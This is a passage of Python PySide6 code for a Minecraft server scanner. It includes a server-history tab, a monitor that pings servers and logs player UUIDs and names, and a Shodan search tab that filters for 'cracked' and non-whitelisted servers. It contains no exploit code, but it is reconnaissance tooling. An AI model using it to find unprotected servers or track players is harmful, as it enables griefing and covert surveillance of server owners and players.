            q_info(self, "Info", "Select one or more.")
            return
        delete_servers_from_db(sel)
        self.set_status(f"Removed {len(sel)} from history.")
        # refresh happens via _notify_server_db_tab

    def export_all(self):
        if not self._entries:
            q_info(self, "Info", "No history to export yet.")
            return
        path = q_ask_save(self, "Export Server History",
                          "Text files (*.txt)", "servers_history.txt")
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as f:
                for e in self._entries:
                    ip = e.get("ip_port", "")
                    motd = e.get("motd", "") or ""
                    online = e.get("players_online", 0)
                    maximum = e.get("max_players", 0)
                    version = e.get("version", "") or "N/A"
                    first = format_db_timestamp(e.get("first_seen", 0))
                    last = format_db_timestamp(e.get("last_seen", 0))
                    f.write(f"{format_result_line(ip, motd, online, maximum, version)}"
                            f" | First seen: {first} | Last seen: {last}\n")
            self.set_status(f"Exported {len(self._entries)} server(s).")
        except Exception as exc:
            q_error(self, "Export", str(exc))

    def _op_done(self, msg):
        """Finish a rescan/recheck: bar away, summary kept across refreshes."""
        self._op_active = False
        self._op_progress = ""
        self._op_note = msg
        self._progress_idle()
        self.set_status(msg)

    def _op_tick(self, msg):
        """One done/total tick: bar forward, text kept across refreshes."""
        self._op_progress = msg
        self.set_status(msg)

    def rescan_selected(self):
        sel = self._selected_ips()
        if not sel:
            q_info(self, "Info", "Select one or more.")
            return
        self._op_note = ""
        self._op_active = True
        self._progress_set(0, len(sel))
        self._op_tick(f"Rescanning: 0/{len(sel)}")

        def on_progress(done, total):
            def ui(d=done, t=total):
                self._progress_set(d, t)
                self._op_tick(f"Rescanning: {d}/{t}")
            self.after(0, ui)

        def work():
            try:
                results, _ = scan_servers_gui(
                    sel, on_progress=on_progress, record_failures=True)
                msg = f"Rescan complete. Responded: {len(results)}."
                self.after(0, lambda msg=msg: self._op_done(msg))
            except Exception as exc:
                err = str(exc)
                self.after(0, lambda err=err: self._op_done(f"Rescan failed: {err}"))

        threading.Thread(target=work, daemon=True).start()

    def recheck_whitelist_selected(self):
        if not self.tree.selection():
            q_info(self, "Recheck Whitelist", "Select one or more server rows first.")
            return
        self._op_note = ""
        self._op_active = True

        def on_progress(done, total):
            self._progress_set(done, total)
            if done >= total:
                self._op_done(f"Whitelist recheck complete for {total} server(s).")
            else:
                self._op_tick(f"Checking whitelist: {done}/{total}")

        queued = check_selected_whitelist(self, self.tree, progress_cb=on_progress)
        if queued:
            self._progress_set(0, queued)
            self._op_tick(f"Checking whitelist: 0/{queued}")
        else:
            self._op_done("Nothing to recheck.")

    def sync_netdb(self):
        try:
            url = (self.netdb_url_edit.text() or "").strip().rstrip("/")
        except Exception:
            url = ""
        try:
            token = (self.netdb_token_edit.text() or "").strip()
        except Exception:
            token = ""
        if not url or not token:
            q_info(self, "Shared DB",
                   "Paste the shared-DB URL (e.g. http://host:8777) and the "
                   "shared token first. Ask whoever runs dbserver.py for them.")
            return
        # Persist immediately so a restart keeps the setup (normie-friendly).
        try:
            netdb_save_config(url, token, netdb_load_config().get("last_sync", 0))
        except Exception:
            pass
        try:
            self.netdb_sync_btn.setEnabled(False)
        except Exception:
            pass
        self.set_status("Syncing shared DB… (uploading new sightings, downloading…)")

        def work(u=url, t=token):
            try:
                summary = netdb_sync_once(u, t)
            except Exception as exc:
                err = str(exc)
                self.after(0, lambda err=err: self._netdb_sync_failed(err))
                return
            self.after(0, lambda summary=summary: self._netdb_sync_done(summary))

        threading.Thread(target=work, daemon=True).start()

    def _netdb_sync_failed(self, err):
        try:
            self.netdb_sync_btn.setEnabled(True)
        except Exception:
            pass
        self.set_status(f"Shared-DB sync failed: {err}")
        q_error(self, "Shared DB", f"Sync failed:\n{err}")

    def _netdb_sync_done(self, summary):
        try:
            self.netdb_sync_btn.setEnabled(True)
        except Exception:
            pass
        try:
            cfg = netdb_load_config()
            if cfg.get("last_sync"):
                self.netdb_sync_btn.setToolTip(
                    "Last sync: " + format_db_timestamp(cfg["last_sync"])
                    + ". Upload new sightings and notes, download other clients' "
                    "servers/notes, refresh last-seen dates both ways.")
        except Exception:
            pass
        # Keep the summary visible: refreshing the table also sets a status,
        # so store the note and let both show up together.
        self._sync_note = (
            f"Shared DB: ↑{summary.get('uploaded', 0)} uploaded "
            f"({summary.get('merged_on_server', 0)} new for server), "
            f"↓{summary.get('downloaded', 0)} downloaded "
            f"({summary.get('inserted', 0)} new, {summary.get('updated', 0)} "
            f"refreshed), server holds {summary.get('total_remote', 0)}. "
            f"Notes: ↑{summary.get('notes_uploaded', 0)} "
            f"↓{summary.get('notes_downloaded', 0)}.")
        if summary.get("notes_unsupported"):
            self._sync_note += " Notes sync not supported by this server."
        if summary.get("notes_error"):
            self._sync_note += f" Notes warning: {summary['notes_error']}"
        self.refresh_from_db()
        self.set_status(self._sync_note)

# ===== Qt port section: qt_monitor (PySide6, 1:1 behavior) =====
"""PySide6 port of ServerMonitorTab (scanner.py lines 6350-6737)."""
import threading
import time

from PySide6.QtCore import QTimer, Qt
from PySide6.QtGui import QColor, QBrush
from PySide6.QtWidgets import (
    QApplication,
    QFormLayout,
    QHBoxLayout,
    QLabel,
    QPlainTextEdit,
    QPushButton,
    QSplitter,
    QSpinBox,
    QTableWidget,
    QTableWidgetItem,
    QVBoxLayout,
    QWidget,
)

SERVER_COLUMNS = ("ip", "status", "players", "version", "cracked", "motd", "last_ping")
PLAYER_COLUMNS = ("uuid", "name", "last_seen")

_SERVER_WIDTHS = {
    "ip": 150,
    "status": 100,
    "players": 110,
    "version": 120,
    "cracked": 90,
    "motd": 260,
    "last_ping": 170,
}
_PLAYER_WIDTHS = {"uuid": 260, "name": 200, "last_seen": 170}


class ServerMonitorTab(QtBaseMixin, QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.monitor_state = load_server_monitor_state()
        self._monitor_thread = None
        self._monitoring = False
        self._monitor_interval = DEFAULT_MONITOR_INTERVAL
        self._stop_event = threading.Event()
        self._last_selected_ip = None
        self._build_ui()
        register_monitor_tab(self)
        self._refresh_server_tree()
        self._refresh_players_tree()

    def _build_ui(self):
        layout = QVBoxLayout(self)

        # --- Input group ---
        layout.addWidget(QLabel("Add servers (one IP:PORT per line):"))
        self.server_input = QPlainTextEdit()
        self.server_input.setMaximumBlockCount(0)
        self.server_input.setFixedHeight(64)
        layout.addWidget(self.server_input)

        btn_row = QHBoxLayout()
        self.add_btn = QPushButton("Add to Monitor")
        self.add_btn.clicked.connect(self.add_servers_from_input)
        btn_row.addWidget(self.add_btn)
        self.clear_btn = QPushButton("Clear Input")
        self.clear_btn.clicked.connect(self.clear_input)
        btn_row.addWidget(self.clear_btn)
        self.remove_btn = QPushButton("Remove Selected")
        self.remove_btn.clicked.connect(self.remove_selected_servers)
        btn_row.addWidget(self.remove_btn)
        self.copy_btn = QPushButton("Copy Selected")
        self.copy_btn.clicked.connect(self.copy_monitored_ips)
        btn_row.addWidget(self.copy_btn)
        self.copy_ips_btn = QPushButton("Copy IPs")
        self.copy_ips_btn.clicked.connect(self.copy_monitored_ips)
        btn_row.addWidget(self.copy_ips_btn)
        btn_row.addStretch(1)
        layout.addLayout(btn_row)

        # --- Control row ---
        ctrl_row = QHBoxLayout()
        ctrl_row.addWidget(QLabel("Ping interval (secs):"))
        self.interval_spin = QSpinBox()
        self.interval_spin.setMinimum(5)
        self.interval_spin.setMaximum(86400)
        self.interval_spin.setValue(DEFAULT_MONITOR_INTERVAL)
        ctrl_row.addWidget(self.interval_spin)
        self.start_btn = QPushButton("Start Monitoring")
        self.start_btn.clicked.connect(self.start_monitoring)
        ctrl_row.addWidget(self.start_btn)
        self.stop_btn = QPushButton("Stop")
        self.stop_btn.clicked.connect(self.stop_monitoring)
        self.stop_btn.setEnabled(False)
        ctrl_row.addWidget(self.stop_btn)
        self.export_btn = QPushButton("Export Player Log")
        self.export_btn.clicked.connect(self.export_players)
        ctrl_row.addWidget(self.export_btn)
        ctrl_row.addStretch(1)
        layout.addLayout(ctrl_row)

        # --- Tables (vertical splitter) ---
        splitter = QSplitter(Qt.Vertical)

        server_wrap = QWidget()
        server_layout = QVBoxLayout(server_wrap)
        server_layout.setContentsMargins(0, 0, 0, 0)
        self.server_tree = ResultTable(SERVER_COLUMNS)
        self.server_tree.setSortingEnabled(True)
        for idx, col in enumerate(SERVER_COLUMNS):
            self.server_tree.setColumnWidth(idx, _SERVER_WIDTHS[col])
        self.server_tree.itemSelectionChanged.connect(self._on_server_selected)
        server_layout.addWidget(self.server_tree)
        splitter.addWidget(server_wrap)

        players_wrap = QWidget()
        players_layout = QVBoxLayout(players_wrap)
        players_layout.setContentsMargins(0, 0, 0, 0)
        players_layout.addWidget(QLabel("Recorded players for selected server:"))
        self.players_tree = ResultTable(PLAYER_COLUMNS)
        self.players_tree.setSortingEnabled(True)
        for idx, col in enumerate(PLAYER_COLUMNS):
            self.players_tree.setColumnWidth(idx, _PLAYER_WIDTHS[col])
        players_layout.addWidget(self.players_tree)
        prow = QHBoxLayout()
        self.copy_names_btn = QPushButton("Copy Username(s)")
        self.copy_names_btn.clicked.connect(self.copy_selected_player_names)
        prow.addWidget(self.copy_names_btn)
        prow.addStretch(1)
        players_layout.addLayout(prow)
        splitter.addWidget(players_wrap)
        splitter.setStretchFactor(0, 3)
        splitter.setStretchFactor(1, 2)
        layout.addWidget(splitter, 1)

        # --- Footer status ---
        self.status_label = QLabel("Monitor idle.")
        layout.addWidget(self.status_label)

    # ---- helpers ----
    def _set_status(self, msg):
        self.status_label.setText(msg)

    def _server_selected_rows(self):
        rows = sorted({i.row() for i in self.server_tree.selectedIndexes()})
        return rows

    def _server_row_values(self, row):
        vals = []
        for col in range(self.server_tree.columnCount()):
            item = self.server_tree.item(row, col)
            vals.append(item.text() if item else "")
        return tuple(vals)

    def _players_selected_rows(self):
        return sorted({i.row() for i in self.players_tree.selectedIndexes()})

    def _players_row_values(self, row):
        vals = []
        for col in range(self.players_tree.columnCount()):
            item = self.players_tree.item(row, col)
            vals.append(item.text() if item else "")
        return tuple(vals)

    def _add_table_row(self, table, values, fg=None, bg=None):
        table.setSortingEnabled(False)
        row = table.rowCount()
        table.insertRow(row)
        for col, val in enumerate(values):
            item = QTableWidgetItem(str(val))
            item.setFlags(item.flags() & ~Qt.ItemIsEditable)
            if fg is not None:
                item.setForeground(QBrush(QColor(fg)))
            if bg is not None:
                item.setBackground(QBrush(QColor(bg)))
            table.setItem(row, col, item)
        table.setSortingEnabled(True)
        return row

    # ---- input actions ----
    def add_servers_from_input(self):
        raw = self.server_input.toPlainText().strip()
        if not raw:
            self._set_status("Paste one or more servers first.")
            return
        added = 0
        invalid = 0
        for line in raw.splitlines():
            ip = get_ip_only(line.strip())
            if not ip:
                continue
            if not is_valid_ip_port(ip):
                invalid += 1
                continue
            if ip in self.monitor_state.get("servers", {}):
                continue
            _ensure_monitor_server_entry(self.monitor_state, ip)
            added += 1
        if added:
            save_server_monitor_state(self.monitor_state)
            self._refresh_server_tree()
            self._set_status(f"Added {added} server(s) to monitor list.")
        elif invalid:
            self._set_status("Skipped invalid entries.")
        else:
            self._set_status("No new servers added.")
        self.server_input.clear()

    def clear_input(self):
        self.server_input.clear()
        self._set_status("Input cleared.")

    def remove_selected_servers(self):
        selected = self._server_selected_rows()
        if not selected:
            q_info(self, "Info", "Select rows to remove.")
            return
        removed = 0
        for row in selected:
            vals = self._server_row_values(row)
            if not vals:
                continue
            ip = vals[0]
            if ip in self.monitor_state.get("servers", {}):
                self.monitor_state["servers"].pop(ip, None)
                removed += 1
        if removed:
            save_server_monitor_state(self.monitor_state)
            self._last_selected_ip = None
            self._refresh_server_tree()
            self._refresh_players_tree(None)
            self._set_status(f"Removed {removed} server(s) from monitor list.")
        else:
            self._set_status("No servers removed.")

    # alias (contract name)
    def remove_selected(self):
        return self.remove_selected_servers()

    def copy_monitored_ips(self):
        selected = self._server_selected_rows()
        if not selected:
            q_info(self, "Info", "Select rows first.")
            return
        ips = []
        for row in selected:
            vals = self._server_row_values(row)
            if vals:
                ips.append(vals[0])
        if not ips:
            q_info(self, "Info", "No valid IPs selected.")
            return
        QApplication.clipboard().setText("\n".join(ips))
        self._set_status(f"Copied {len(ips)} monitored server(s).")

    # alias (contract name)
    def copy_ips(self):
        return self.copy_monitored_ips()

    def copy_selected_player_names(self):
        selected = self._players_selected_rows()
        if not selected:
            q_info(self, "Info", "Select player rows first.")
            return
        names = []
        for row in selected:
            vals = self._players_row_values(row)
            if vals and len(vals) >= 2:
                name = vals[1]
                if isinstance(name, str) and name.strip():
                    names.append(name.strip())
        if not names:
            q_info(self, "Info", "No player names selected.")
            return
        QApplication.clipboard().setText("\n".join(names))
        self._set_status(f"Copied {len(names)} player name(s).")

    def start_monitoring(self):
        if self._monitoring:
            return
        interval = self._read_interval()
        if not interval:
            q_info(self, "Info", "Enter a valid interval (in seconds).")
            return
        ips = self._get_monitored_ips()
        if not ips:
            q_info(self, "Info", "Add at least one server to monitor.")
            return
        self._monitor_interval = interval
        self._stop_event.clear()
        self._monitor_thread = threading.Thread(target=self._monitor_loop, daemon=True)
        self._monitor_thread.start()
        self._monitoring = True
        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self._set_status(f"Monitoring {len(ips)} server(s) every {interval}s.")

    # alias (contract name)
    def start_monitor(self):
        return self.start_monitoring()

    def stop_monitoring(self):
        if not self._monitoring:
            return
        self._stop_event.set()
        self._monitoring = False
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        self._set_status("Monitoring paused.")

    # alias (contract name)
    def stop_monitor(self):
        return self.stop_monitoring()

    def _monitor_loop(self):
        while not self._stop_event.is_set():
            start = time.time()
            try:
                self._run_monitor_pass()
            except Exception as exc:
                err = str(exc)
                self.after(0, lambda err=err: self._set_status(f"Monitor error: {err}"))
            elapsed = time.time() - start
            wait = max(0, self._monitor_interval - elapsed)
            if self._stop_event.wait(wait):
                break

    def _run_monitor_pass(self):
        ips = self._get_monitored_ips()
        if not ips:
            self.after(0, lambda: self._set_status("No servers configured to monitor."))
            return
        self.after(0, lambda: self._set_status(f"Pinging {len(ips)} server(s)..."))
        cycle_ts = time.time()
        results, _ = scan_servers_gui(
            ips, record_failures=True)
        processed = set()

        if results:
            self.after(0, lambda: self._set_status(f"Re-checking cracked status for {len(results)} online server(s)..."))

            def on_cracked_progress(done, total):
                self.after(0, lambda d=done, t=total: self._set_status(f"Re-checking cracked status: {d}/{t}"))

            results = verify_monitor_cracked_results(results, progress_cb=on_cracked_progress)

        for result in results:
            ip = result.get("ip")
            if not ip:
                continue
            update_server_monitor_entry(self.monitor_state, ip, result, cycle_ts)
            processed.add(ip)
        for ip in ips:
            if ip not in processed:
                mark_server_offline_in_state(self.monitor_state, ip, cycle_ts)
        save_server_monitor_state(self.monitor_state)
        self.after(0, self._refresh_server_tree)
        self.after(0, self._refresh_players_tree)
        self.after(0, lambda: self._set_status(f"Monitor cycle complete ({len(ips)} servers)."))

    def export_players(self):
        ip = self._last_selected_ip
        if not ip:
            q_info(self, "Info", "Select a server first.")
            return
        entry = self.monitor_state.get("servers", {}).get(ip)
        if not entry:
            q_info(self, "Info", "Server data unavailable.")
            return
        log = entry.get("player_log", {})
        if not log:
            q_info(self, "Info", "No player data for this server yet.")
            return
        safe_name = ip.replace(":", "_")
        path = q_ask_save(
            self,
            "Export Player Log",
            f"{safe_name}_players.txt",
            "Text files (*.txt)",
        )
        if not path:
            return
        rows = sorted(log.items(), key=lambda kv: kv[1].get("last_seen", 0), reverse=True)
        with open(path, "w", encoding="utf-8") as f:
            for uid, data in rows:
                name = data.get("name", "")
                seen = format_timestamp(data.get("last_seen"))
                f.write(f"{uid} | {name} | Last seen: {seen}\n")
        self._set_status(f"Exported {len(rows)} player entries for {ip}.")

    # alias (contract name)
    def export(self):
        return self.export_players()

    def _get_monitored_ips(self):
        return list(self.monitor_state.get("servers", {}).keys())

    def _read_interval(self):
        try:
            val = int(self.interval_spin.value())
            return max(5, val)
        except Exception:
            return None

    def _refresh_server_tree(self):
        current = self._last_selected_ip
        target_row = None
        self.server_tree.setSortingEnabled(False)
        self.server_tree.setRowCount(0)
        for ip in sorted(self.monitor_state.get("servers", {})):
            entry = self.monitor_state["servers"][ip]
            players = entry.get("players_online", 0)
            max_players = entry.get("max_players", 0)
            status = entry.get("last_status", "unknown")
            last_ping = format_timestamp(entry.get("last_ping"))
            version = entry.get("version", "N/A")
            cracked = cracked_display(entry.get("cracked"))
            motd = display_text(entry.get("motd", ""), MAX_MOTD_CHARS)
            offline = status.strip().lower() != "online" and status.strip()
            row = self._add_table_row(
                self.server_tree,
                (ip, status.title(), f"{players}/{max_players}", version, cracked, motd, last_ping),
                bg="#ffe6e6" if offline else None,
            )
            if ip == current:
                target_row = row
        self.server_tree.setSortingEnabled(True)
        if target_row is not None:
            self.server_tree.selectRow(target_row)
            item = self.server_tree.item(target_row, 0)
            if item is not None:
                self.server_tree.scrollToItem(item)

    def _refresh_players_tree(self, ip=None):
        if ip is None:
            ip = self._last_selected_ip
        self.players_tree.setSortingEnabled(False)
        self.players_tree.setRowCount(0)
        if not ip:
            self.players_tree.setSortingEnabled(True)
            return
        entry = self.monitor_state.get("servers", {}).get(ip)
        if not entry:
            self.players_tree.setSortingEnabled(True)
            return
        current_online = set(entry.get("current_players") or [])
        rows = []
        for uid, pdata in entry.get("player_log", {}).items():
            rows.append((uid, pdata.get("name", ""), pdata.get("last_seen", 0)))
        rows.sort(key=lambda item: item[2], reverse=True)
        for uid, name, last_seen in rows:
            online = uid in current_online
            self._add_table_row(
                self.players_tree,
                (uid, name, format_timestamp(last_seen)),
                fg="#0b8f0b" if online else None,
            )
        self.players_tree.setSortingEnabled(True)

    def _on_server_selected(self):
        selection = self._server_selected_rows()
        if not selection:
            self._last_selected_ip = None
            self._refresh_players_tree(None)
            return
        vals = self._server_row_values(selection[0])
        if not vals:
            return
        self._last_selected_ip = vals[0]
        self._refresh_players_tree(self._last_selected_ip)

    def reload_state(self):
        self.monitor_state = load_server_monitor_state()
        if self._last_selected_ip not in self.monitor_state.get("servers", {}):
            self._last_selected_ip = None
        self._refresh_server_tree()
        self._refresh_players_tree(self._last_selected_ip)


# ===== Qt port section: qt_shodan (PySide6, 1:1 behavior) =====
"""PySide6 port of ShodanTab (scanner.py lines 6740-7369). 1:1 logic port.

Original: class ShodanTab(ttk.Frame) with ttk.Treeview tables, tk.StringVar/
BooleanVar state, messagebox/simpledialog/filedialog, self.after / threading.

Qt mapping:
  ttk.Frame -> QWidget + layouts (QSplitter vertical replaces tk.PanedWindow)
  ttk.Entry(query) -> QLineEdit
  ttk.Combobox (editable) -> QComboBox (editable)
  ttk.Checkbutton -> QCheckBox
  ttk.Button -> QPushButton (exact same labels)
  ttk.Treeview -> ResultTable (QTableWidget-based, from qt_helpers)
  tk.StringVar status -> QLabel; set_status sets text
  self.after -> QtBaseMixin.after (QTimer.singleShot)
  messagebox -> q_info / q_error; simpledialog -> q_ask_string;
    filedialog -> q_ask_save; ask_reason_with_whitelist / ensure_shodan_key_ui
    from qt_helpers (QInputDialog-based)
  clipboard_clear/append -> QApplication.clipboard().setText
Backend refs (search_shodan, parse_*, scan_servers_gui, verifiers, etc.)
imported from scanner module as-is (guarded import so module loads standalone).
No QPlainTextEdit in original ShodanTab: none added here.
Note: original ShodanTab.search_players references self.player_search_var
which is never created in ShodanTab._build_ui (only BulkTab/JSONTab create
it) and has no search entry/button wired. Port keeps the method with
identical logic, reading from an optional player_search_edit if present.
"""

import os
import threading

from PySide6.QtWidgets import (
    QApplication,
    QCheckBox,
    QComboBox,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QPushButton,
    QSplitter,
    QVBoxLayout,
    QWidget,
    QAbstractItemView,
)
from PySide6.QtCore import Qt


# Backend refs as-is (same names as scanner.py globals).
SEARCH_COLS = ("ip", "motd", "players", "version")
SCAN_COLS = ("ip", "motd", "players", "version", "cracked", "whitelist", "active_players")


def _table_row_values(table, row):
    """Return list of cell texts for QTableWidget-like table row."""
    cols = table.columnCount()
    out = []
    for c in range(cols):
        item = table.item(row, c)
        out.append(item.text() if item is not None else "")
    return out


def _selected_rows(table):
    """Sorted unique selected row indices (SelectRows mode)."""
    rows = set()
    for idx in table.selectionModel().selectedRows():
        rows.add(idx.row())
    # Fallback for cell selection without row selection model update
    for item in table.selectedItems():
        rows.add(item.row())
    return sorted(rows)


class ShodanTab(QWidget, QtBaseMixin):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.results = []  # list[tuple(ip,motd,players,version)]
        self.scan_rows = []
        self._in_ignore = False
        self._version_filter = "All versions"
        self._build_ui()
        self._current_scan_ip = None
        self._scan_row_map = {}
        self._cracked_job_id = 0
        self._whitelist_job_id = 0

    # ---------- UI ----------
    def _build_ui(self):
        root = QVBoxLayout(self)
        root.setContentsMargins(8, 8, 8, 8)

        pane = QSplitter(Qt.Vertical, self)
        root.addWidget(pane, 1)

        pane_top = QWidget(pane)
        top_layout = QVBoxLayout(pane_top)
        top_layout.setContentsMargins(0, 0, 0, 0)
        pane.addWidget(pane_top)

        pane_bottom = QWidget(pane)
        bottom_layout = QVBoxLayout(pane_bottom)
        bottom_layout.setContentsMargins(0, 0, 0, 0)
        pane.addWidget(pane_bottom)
        pane.setSizes([420, 280])

        # --- top bar ---
        bar = QWidget(pane_top)
        bar_layout = QHBoxLayout(bar)
        bar_layout.setContentsMargins(8, 8, 8, 4)
        bar_layout.addWidget(QLabel("Query (without 'minecraft'): ", bar))
        self.query_edit = QLineEdit(bar)
        self.query_edit.setMinimumWidth(340)
        bar_layout.addWidget(self.query_edit)
        self.search_btn = QPushButton("Search", bar)
        self.search_btn.clicked.connect(self.do_search)
        bar_layout.addWidget(self.search_btn)
        self.export_search_btn = QPushButton("Export Search…", bar)
        self.export_search_btn.clicked.connect(self.export_search_results)
        bar_layout.addWidget(self.export_search_btn)
        bar_layout.addWidget(QLabel("Version:", bar))
        self.version_filter_combo = QComboBox(bar)
        self.version_filter_combo.setEditable(True)
        self.version_filter_combo.addItem("All versions")
        self.version_filter_combo.setMinimumWidth(140)
        self.version_filter_combo.currentTextChanged.connect(
            lambda _t: self._refresh_search_tree()
        )
        self.version_filter_combo.lineEdit().textChanged.connect(
            lambda _t: self._refresh_search_tree()
        )
        bar_layout.addWidget(self.version_filter_combo)
        bar_layout.addStretch(1)
        top_layout.addWidget(bar)

        # --- mid: search table + right buttons ---
        mid = QWidget(pane_top)
        mid_layout = QHBoxLayout(mid)
        mid_layout.setContentsMargins(8, 4, 8, 4)
        top_layout.addWidget(mid, 1)

        self.tree = ResultTable(mid, list(SEARCH_COLS))
        self.tree.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.tree.setSelectionMode(QAbstractItemView.ExtendedSelection)
        mid_layout.addWidget(self.tree, 1)
        try:
            _get_icon_manager().attach_to_tree(self.tree)
        except Exception:
            pass


        right = QWidget(mid)
        right_layout = QVBoxLayout(right)
        right_layout.setContentsMargins(8, 0, 0, 0)
        mid_layout.addWidget(right)

        self.copy_btn = QPushButton("Copy IP(s)", right)
        self.copy_btn.clicked.connect(self.copy_selected)
        right_layout.addWidget(self.copy_btn)
        self.ignore_btn = QPushButton("Add to Ignore", right)
        self.ignore_btn.clicked.connect(self.ignore_selected)
        right_layout.addWidget(self.ignore_btn)
        self.save_btn = QPushButton("Add to Saved", right)
        self.save_btn.clicked.connect(self.save_selected)
        right_layout.addWidget(self.save_btn)
        self.monitor_btn = QPushButton("Add to Monitor", right)
        self.monitor_btn.clicked.connect(self.add_search_selected_to_monitor)
        right_layout.addWidget(self.monitor_btn)
        sep = QWidget(right)
        sep.setFixedHeight(8)
        right_layout.addWidget(sep)
        self.scan_sel_btn = QPushButton("Scan Selected", right)
        self.scan_sel_btn.clicked.connect(self.scan_selected)
        right_layout.addWidget(self.scan_sel_btn)
        self.scan_all_btn = QPushButton("Scan All", right)
        self.scan_all_btn.clicked.connect(self.scan_all)
        right_layout.addWidget(self.scan_all_btn)
        self.only_players_cb = QCheckBox("Only players > 0", right)
        self.only_players_cb.setChecked(True)
        right_layout.addWidget(self.only_players_cb)
        self.only_cracked_cb = QCheckBox("Only cracked servers", right)
        self.only_cracked_cb.setChecked(False)
        right_layout.addWidget(self.only_cracked_cb)
        self.check_whitelist_cb = QCheckBox("Check whitelist", right)
        self.check_whitelist_cb.setChecked(False)
        right_layout.addWidget(self.check_whitelist_cb)
        right_layout.addStretch(1)

        # --- bottom: scan output table ---
        bottom_layout.addWidget(
            QLabel("Scan Output (select to copy/save/ignore):", pane_bottom)
        )
        self.scan_tree = ResultTable(pane_bottom, list(SCAN_COLS))
        self.scan_tree.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.scan_tree.setSelectionMode(QAbstractItemView.ExtendedSelection)
        bottom_layout.addWidget(self.scan_tree, 1)
        try:
            _get_icon_manager().attach_to_tree(self.scan_tree)
        except Exception:
            pass


        # --- footer (pinned) ---
        footer = QWidget(self)
        footer_layout = QHBoxLayout(footer)
        footer_layout.setContentsMargins(0, 6, 0, 0)
        root.addWidget(footer)

        self.copy_scan_btn = QPushButton("Copy IP(s)", footer)
        self.copy_scan_btn.clicked.connect(self.copy_scan_selected)
        footer_layout.addWidget(self.copy_scan_btn)
        self.ignore_scan_btn = QPushButton("Add to Ignore", footer)
        self.ignore_scan_btn.clicked.connect(self.ignore_scan_selected_from_output)
        footer_layout.addWidget(self.ignore_scan_btn)
        self.save_scan_btn = QPushButton("Add to Saved", footer)
        self.save_scan_btn.clicked.connect(self.save_scan_selected_from_output)
        footer_layout.addWidget(self.save_scan_btn)
        self.monitor_scan_btn = QPushButton("Add to Monitor", footer)
        self.monitor_scan_btn.clicked.connect(self.add_scan_output_selected_to_monitor)
        footer_layout.addWidget(self.monitor_scan_btn)
        self.export_scan_btn = QPushButton("Export Scan…", footer)
        self.export_scan_btn.clicked.connect(self.export_scan_output)
        footer_layout.addWidget(self.export_scan_btn)
        self.check_wl_btn = QPushButton("Check Whitelist", footer)
        self.check_wl_btn.clicked.connect(
            lambda: check_selected_whitelist(self, self.scan_tree)
        )
        footer_layout.addWidget(self.check_wl_btn)

        self.status_label = QLabel("Ready.", footer)
        footer_layout.addWidget(self.status_label, 1)

    def set_status(self, msg):
        self.status_label.setText(msg)

    # ---------- version filter ----------
    def _version_filter_text(self):
        return self.version_filter_combo.currentText() or "All versions"

    def _update_version_filter_choices(self, rows):
        choices = collect_version_options(rows)
        current = self._version_filter_text() or "All versions"
        self.version_filter_combo.blockSignals(True)
        try:
            self.version_filter_combo.clear()
            self.version_filter_combo.addItems(choices)
            if current not in choices:
                current = "All versions"
            self.version_filter_combo.setCurrentText(current)
        finally:
            self.version_filter_combo.blockSignals(False)

    def _refresh_search_tree(self):
        self.tree.clear_rows()
        for row in self.results:
            if version_filter_allows(row[3], self._version_filter_text()):
                self.tree.add_row(row)

    def _refresh_scan_tree(self):
        self.scan_tree.clear_rows()
        for row in self.scan_rows:
            if version_filter_allows(row[3], self._version_filter_text()):
                self.scan_tree.add_row(row)

    # ---------- search ----------
    def do_search(self):
        if shodan is None:
            self.set_status("Shodan search needs the 'shodan' package (pip install shodan).")
            q_error(self, "Shodan",
                    "The 'shodan' package is not installed.\n"
                    "Run: pip install shodan\n"
                    "Everything else in the scanner works without it.")
            return
        q = self.query_edit.text().strip()
        full_query = f"minecraft {q}" if q else "minecraft"

        # MAIN THREAD: ensure key (may open a dialog)
        key = ensure_shodan_key_ui(self)
        if not key:
            self.set_status("Search canceled: no Shodan API key.")
            return

        self.set_status(f"Searching: {full_query}")
        self.tree.clear_rows()

        def work(k=key, fq=full_query):
            try:
                matches = search_shodan(fq, k) or []
                rows = []
                for m in matches:
                    ip = f"{m.get('ip_str')}:{m.get('port', 25565)}"
                    if is_ignored(ip):
                        continue
                    data = m.get("data", "")
                    motd = parse_description_from_raw(data)
                    players = parse_players(data)
                    version = parse_version(data)
                    rows.append((ip, motd, players, version))
                self.results = rows
                self.scan_rows = []

                def insert_all():
                    self._update_version_filter_choices(rows)
                    self._refresh_search_tree()
                    self.set_status(f"Found {len(rows)} (ignored filtered).")

                self.after(0, insert_all)

            except Exception as e:
                # Preserve original invalid-key handling (shodan.APIError branch).
                msg = str(e)
                is_api_error = False
                try:
                    is_api_error = shodan is not None and isinstance(e, shodan.APIError)
                except Exception:
                    is_api_error = False

                def report_error():
                    self.set_status(f"Search failed: {msg}")
                    if is_api_error and (
                        "invalid" in msg.lower() or "unauthorized" in msg.lower()
                    ):
                        try:
                            if os.path.exists(SHODAN_KEY_PATH):
                                os.remove(SHODAN_KEY_PATH)
                        except Exception:
                            pass
                        q_error(
                            self,
                            "Shodan",
                            "The Shodan API key appears to be invalid.\n"
                            "I removed shodan_key.txt. Search again and enter a valid key.",
                        )

                self.after(0, report_error)

        threading.Thread(target=work, daemon=True).start()
        return

    # ---------- selection helpers ----------
    def _search_selected_ips(self):
        sel = []
        for row in _selected_rows(self.tree):
            vals = _table_row_values(self.tree, row)
            if vals:
                sel.append(vals[0])
        return list(dict.fromkeys(sel))

    def _all_selected_ips(self):
        ips = self._search_selected_ips()
        for vals in self._scan_selected_rows():
            if vals:
                ips.append(vals[0])
        seen = []
        for ip in ips:
            if ip not in seen:
                seen.append(ip)
        return seen

    # ---- Scan Output helpers ----
    def _scan_selected_rows(self):
        out = []
        for row in _selected_rows(self.scan_tree):
            vals = _table_row_values(self.scan_tree, row)
            if vals:
                out.append(vals)
        return out

    def copy_scan_selected(self):
        rows = self._scan_selected_rows()
        if not rows:
            q_info(self, "Info", "Select scan output rows.")
            return
        ips = [row[0] for row in rows]
        QApplication.clipboard().setText("\n".join(ips))
        self.set_status(f"Copied {len(ips)} IP(s) from scan output.")

    def ignore_selected(self):
        sel = self._all_selected_ips()
        if not sel:
